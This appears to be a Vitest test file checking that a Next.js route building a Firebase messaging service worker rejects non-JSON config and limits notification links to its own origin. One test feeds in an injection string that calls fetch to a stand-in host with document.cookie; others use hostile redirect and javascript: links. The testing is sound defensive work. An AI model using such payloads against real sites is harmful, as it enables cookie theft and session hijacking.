import { afterEach, describe, expect, it, vi } from "vitest";
import { GET } from "@/app/firebase-messaging-sw.js/route";

afterEach(() => vi.unstubAllEnvs());

describe("/firebase-messaging-sw.js", () => {
  it("embeds a valid config as re-serialised JSON", async () => {
    vi.stubEnv("NEXT_PUBLIC_FIREBASE_CONFIG", '{ "apiKey": "k", "projectId": "p", "messagingSenderId": "1" }');
    const body = await GET().text();
    expect(body).toContain('firebase.initializeApp({"apiKey":"k","projectId":"p","messagingSenderId":"1"});');
  });

  it("refuses a config that is not JSON instead of pasting it into the worker", async () => {
    vi.stubEnv("NEXT_PUBLIC_FIREBASE_CONFIG", "{});fetch('//evil.example/'+document.cookie);({");
    const body = await GET().text();
    expect(body).not.toContain("evil.example");
    expect(body).not.toContain("initializeApp");
  });

  it("only lets a notification open a page on this site", async () => {
    vi.stubEnv("NEXT_PUBLIC_FIREBASE_CONFIG", '{"apiKey":"k","projectId":"p","messagingSenderId":"1"}');
    const body = await GET().text();
    expect(body).toContain("function safeLink");
    expect(body).toContain("url.origin === self.location.origin");
    // Evaluate the worker's helper itself against hostile links.
    const fn = body.slice(body.indexOf("function safeLink"), body.indexOf("messaging.onBackgroundMessage"));
    const safeLink = new Function("self", `${fn}; return safeLink;`)({
      location: { origin: "https://app.example" },
    }) as (l?: string) => string;
    expect(safeLink("/dashboard/member")).toBe("https://app.example/dashboard/member");
    expect(safeLink("https://evil.example/x")).toBe("/");
    expect(safeLink("//evil.example")).toBe("/");
    expect(safeLink("javascript:alert(1)")).toBe("/");
    expect(safeLink(undefined)).toBe("https://app.example/");
  });
});
